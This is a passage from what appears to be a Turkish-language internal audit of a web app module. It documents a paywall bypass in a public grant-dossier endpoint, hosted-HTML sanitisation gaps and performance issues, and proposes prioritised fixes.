`details` varsa motor hedef programı bulup daha uzun prompt ve `GRANT_DOSSIER_MAX_OUTPUT_TOKENS` ile tam dosya üretiyor: `engine.ts:316-360`. Dönen `dossier` bütçe tabloları, iş paketleri, ekip matrisi, ticarileşme, kurum şablonu ve şartname atıflarını içeriyor: `engine.ts:388-430`.

Public route bunu açıkça `dossier` alanıyla döndürüyor: `app/api/tezgah/grant/generate/route.ts:65-94`. Ücretsiz üyede `renderGrantProjectText(result)` arşive yazılıyor: `grant/generate/route.ts:57-64`; renderer "Tam Proje Başvuru Dosyası" başlığı ve tüm tabloları basıyor: `lib/tezgah/grant/render.ts:79-131`.

Buna karşılık ürün copy'si tam dosyanın tek seferlik paketle açıldığını söylüyor: `components/hibe/project-desk.tsx:241-243`; fiyat vitrini aynı şeyi yazıyor: `lib/pricing/public-vitrine.ts:351-370`.

Meşru UI bu açığa bağımlı değil: `project-desk` ön taslak için `grant/generate`, `details` varsa ücretli `grant/dossier` çağırıyor: `components/hibe/project-desk.tsx:119-138,150-178`. Bu da düzeltmeyi düşük riskli yapıyor.

#### 3.4.4 Performans gözlemleri

1. **İstemci:** `workbench.tsx` 139.784 bayt / 3.513 satır. Önizlemeler dynamic olsa da export ve builder yardımcıları ana chunk'a girmeye aday. Bu dosya aynı zamanda kota, geçmiş, guest local storage, sitelerim köprüsü, ödeme duvarı, tüm araç formları ve çıktı render'ını taşıyor.
2. **Sunucu:** `/tezgah` oturumlu kullanıcı için tek `User` satırı okuyor; bu çok ağır değil (`loadIdentityBoard` tek indexed lookup + 2 sn timeout): `app/tezgah/page.tsx:87-93`; `lib/kernel/identity/load.ts:25-71`.
3. **Sitelerim:** `publishedHtml` overfetch yukarıda P2.
4. **Public okuma:** quota/offers rate-limitsiz ve DB'li.
5. **Gereksiz kota okuma:** dukkan preview ücretsiz olmasına rağmen `peekTezgahQuota` çağırıyor.

#### 3.4.5 Operasyonel notlar

- Rate-limit Redis/KV zorunluluğu için OPS-5 build kapısı mevcut; bu güçlü.
- `GUEST_SUBJECT_SALT` için aynı zorunluluk yok.
- License-gap için Inngest + cron + admin heal/refund zinciri mevcut; bu iyi, ama alarm sürekliliği operasyonel kontrol listesinde kalmalı.
- Guest claim teslimatı için `scripts/ops-check-undelivered-guest-claims.ts` var; misafir checkout'un "para alındı ama e-posta ulaşmadı" riski izlenebiliyor.

---

## 4. Faz 6 tedavi önerileri — düşük riskli / yüksek etkili

Aşağıdaki sıra önce gelir ve güvenlik kontrolünü kapatmayı, sonra performans/UX kazançlarını hedefler.

### 1. Hibe tam dosya bypass'ını kapat — **P0, küçük diff, çok yüksek etki**

Önerilen kural:

- `/api/tezgah/grant/generate` public ucunda `details` varsa istek reddedilsin (`400`/`402`) veya `details` yok sayılıp yalnız ön taslak dönsün.
- Daha güvenli ürün davranışı: `details` gövdede varsa açık mesajla `/panel/hibe` ücretli akışına yönlendir.
- `generateGrantProject` motorunu değiştirmek gerekmez; paid route aynı motoru `prepaid` ile kullanmaya devam edebilir.
- Test güncellemesi: public route details reddi, paid route LLM öncesi 402, meşru `project-desk` akışı.

Neden düşük riskli: Meşru UI zaten details için `/api/tezgah/grant/dossier` çağırıyor (`components/hibe/project-desk.tsx:162`).

### 2. Hibe dış linklerini `/hibe` kamu vitrinine çevir — **P1, trivial diff**

- `OUTREACH_VERTICAL_LINKS.HIBE`, `B2B_GRANT_URL` ve coach `grant` href'i `/hibe` olmalı.
- İstenirse `/hibe?kaynak=...` veya `/hibe#dosya` ile derin bağlama yapılabilir.
- `/tezgah?tool=grant` legacy redirect'i oturumlu kullanıcı için `/panel/hibe` olarak kalabilir; anonim kullanıcıyı kamu vitrine çevirmek ayrıca düşünülebilir.

### 3. Hosted HTML güvenliğini derinleştir — **P1, küçük-orta diff**

En düşük riskli ilk adımlar:

- Meta etiketlerini regex yerine ayrı ayrıştırıcı/basit tag scanner ile değerlendir; `http-equiv` özniteliği nerede olursa olsun `refresh` değerini reddet.
- Form `action` için allowlist uygula: başlangıçta yalnız `https://api.whatsapp.com/send` veya platformun bilinen iletişim uçları.
- Dış bağlantılar serbest kalabilir; fakat form post endpoint'i ve meta refresh ayrı risk sınıfıdır.
- Re-test: reversed attribute meta refresh mutlaka `ok:false` olmalı.

### 4. Dükkan/mobil arşiv provenance'ını mühürle — **P1, orta diff ama mimari olarak doğru**

Seçenekler:

1. `claim-guest` içinde `dukkan`/`mobil` için istemciden gelen HTML'i güvenilir sayma; yalnız form `values` saklayıp sunucuda aynı şablonu yeniden render et.
2. Veya sunucu üretiminde çıktıya imzalı manifest/hash ekle; publish yalnız imzası doğrulanan arşiv çıktısını kabul etsin.
3. En azından `claim-guest` çıktısını `inspectHostedHtml` + `inspectDukkanDelivery`/mobil eşdeğeri ile doğrula ve structural seal'ları geçmeyeni reddet.

Bu adım yalnız kötüye kullanımı değil, bozulmuş localStorage verisinin canlıya çıkmasını da azaltır.

### 5. `quota` ve `offers` için ucuz koruma ekle — **P1/P2, küçük diff**

- Her iki GET için IP başına ör. 60/10 dk veya ürün trafiğine uygun bir `webRead` rate-limit.
- Katalog tutarlarını 30-120 sn süreç/edge cache ile oku; oturumdan bağımsız kısım zaten ortak.
- Quota için `lite` havuzunda gereksiz paket/kredi okumasını azalt; `paywall` yalnız kota dolunca hesaplanabilir.
- İstemci tarafında araç değişiminde aynı pool için quota çağrısını memoize et.

### 6. Misafir üretimlerinde de Idempotency-Key bas — **P2, çok küçük diff**

`productionHeaders()` içindeki `signedIn` koşulunu kaldırıp her üretim niyeti için UUID üret. Gövde değişiminde rotate mantığı zaten var. Bu, çift tık/retry kaynaklı haksız kota düşümünü azaltır.

### 7. Misafir kota copy'sini ve ölçümü teknik gerçeğe hizala — **P2**

- "3/gün" metni normal cihaz davranışını anlatmalı; abuse hard-cap metriği ayrıca izlenmeli.
- Analytics'e `guest_ip_day_cap_hit` ve `guest_new_device_without_cookie` benzeri olaylar eklenebilir.
- Tetkik "ömür boyu 1" cümlesi misafir bağlamında teknik olarak katı değil; copy ya "bu cihazda/hesapta" diye netleşmeli ya da ürün 24/gün hard-cap'i kabul ettiğini içerde belgelemeli.

### 8. `GUEST_SUBJECT_SALT` üretim build kapısı ekle — **P2, küçük diff**

OPS-5 rate-limit kapısının yanına:

- production/Vercel production'da `GUEST_SUBJECT_SALT` ≥32 bayt zorunlu;
- eksikse build düşer;
- geliştirme/test etkilenmez.

### 9. SEO/Schema paket tutarlılığını düzelt — **P2, küçük-orta diff**

- Public hosted satıra `tier` alanını ekle.
- Üst sayfa JSON-LD'yi yalnız `tierAllowsSeoSchema(tier)` ise bas.
- "SEO desteği" için iki yoldan birini seç:
  1. Güvenli sanitize edilmiş HTML'i arama motoruna doğrudan, kullanıcıya ise sandbox'ta sunmak;
  2. Veya paket copy'sinde iframe/sandbox sınırını açıkça yazmak.

### 10. Performans için iki hızlı kazanç — **P2/P3**

- `loadHostedOwnerBoard` select listesinden `publishedHtml` kaldır.
- `workbench.tsx` içinde DOCX/PDF/ZIP/pro-studio builder'ları yalnız ilgili indirme/araç aktifken dynamic import et. İlk hedef bundle analiziyle doğrulanmalı; dosya boyutu tek başına kesin bundle ölçüsü değildir.

### 11. Kalan session endpoint'lerine makul kullanıcı tavanı ekle — **P3**

- `grant/dossier`: kullanıcı başına ör. 10/10 dk.
- `outputs/[id]`: kullanıcı başına ör. 60/10 dk.
- Amaç normal kullanımı kesmek değil, rezervasyon/DB şişmesini ve çılgın polling'i sınırlamak.

### 12. Operasyon kontrol listesine iki canlı doğrulama ekle — **P3**

- `license-gap-scan` Inngest/cron'un gerçekten çalıştığını gösteren son başarılı çalışma metriği.
- `ops-check-undelivered-guest-claims` çıktısının günlük sıfır/artan trend takibi.

---

## Kapanış hükmü

`/tezgah` modülü rastgele yazılmış bir deneme yüzeyi değil; kota transaction'ları, ödeme idempotency'si, bütçe zırhı, SSRF pinleme, hosted abonelik teslimi ve dürüst fiyat/kapalı satış yaklaşımı ciddi mühendislik içeriyor. Buna rağmen iki konu modül puanını belirgin düşürüyor:

1. **Tam hibe dosyasının public uçtan ücretsiz üretilebilmesi** — acil ve doğrudan gelir etkili.
2. **Hosted yayın içeriğinin güven/sanitize sınırı** — betiksiz olsa bile phishing ve platform itibarı riski taşıyan statik içerik açığı.

Bunların ikisi de büyük mimari değişiklik gerektirmiyor. İlk tedavi dalında hibe bypass'ı, hibe linkleri, meta-refresh guard ve quota/offers rate-limit kapatılırsa modülün güven/gelir duruşu hızla güçlenir.

---

## Ek: Doğrulanamayan / koşullu konular

- **Canlı env görülemedi.** `GUEST_SUBJECT_SALT` canlıda tanımlıysa P2-8 maddesi düşer; tanımlı değilse çok instance'ta kota/imza ayrışması gerçek risktir.
- **Gerçek istemci bundle ölçülmedi.** `workbench.tsx` kaynak boyutu güçlü bir darboğaz adayıdır; kesin chunk ağırlığı `next build` analiziyle doğrulanmalı.
- **Tam test süiti bu audit kapsamında çalıştırılmadı** (kaynak kod değişikliği yok). Tedavi uygulanırken `.windsurfrules` §4 komutları zorunludur.
